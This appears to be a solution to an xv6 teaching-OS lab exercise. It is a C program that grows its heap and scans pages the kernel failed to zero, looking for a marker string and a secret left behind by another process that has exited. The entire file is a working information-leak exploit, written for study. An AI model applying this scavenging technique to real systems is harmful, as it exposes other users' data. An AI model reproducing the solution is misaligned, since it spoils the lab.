#include "kernel/types.h"
#include "kernel/fcntl.h"
#include "user/user.h"
#include "kernel/riscv.h"

// The kernel (syscall lab build) does not clear newly allocated pages,
// so memory freed by a process that exited still holds its contents.
// secret.c writes the marker "This may help." followed by the secret
// 16 bytes later, then exits.  We grow our heap and scan the pages we
// receive for the marker; when found, print the secret that follows it.

#define SECRET_OFF 16

// Built byte-by-byte so the marker itself is not a string literal
// sitting in our own (scanned?) memory.
static char marker[15] = {
  'T','h','i','s',' ','m','a','y',' ','h','e','l','p','.','\0'
};

int
main(int argc, char *argv[])
{
  char *heap = sbrk(0);
  char *p;
  int round;

  for(round = 0; round < 3; round++){
    // Ask for a large chunk: the freed pages of secret are deep in
    // the freelist, buried under pages freed by the shell and exec.
    if(sbrk(128 * 4096) == (char*)-1){
      fprintf(2, "attack: sbrk failed\n");
      exit(1);
    }

    for(p = heap; p + 14 + SECRET_OFF < sbrk(0); p++){
      if(memcmp(p, marker, 14) == 0){
        // Reject stale console-buffer lookalikes: a real secret is a
        // short string of printable characters ending in a NUL.
        char *s = p + SECRET_OFF;
        int len = 0, ok = 1;
        for(; len < 32; len++){
          if(s[len] == '\0')
            break;
          if(s[len] < ' ' || s[len] > '~' ||
             s[len] == '(' || s[len] == ')'){
            ok = 0;
            break;
          }
        }
        if(ok && len > 0 && len < 32){
          printf("%s\n", s);
          exit(0);
        }
      }
    }
    heap = sbrk(0);
  }

  exit(1);
}
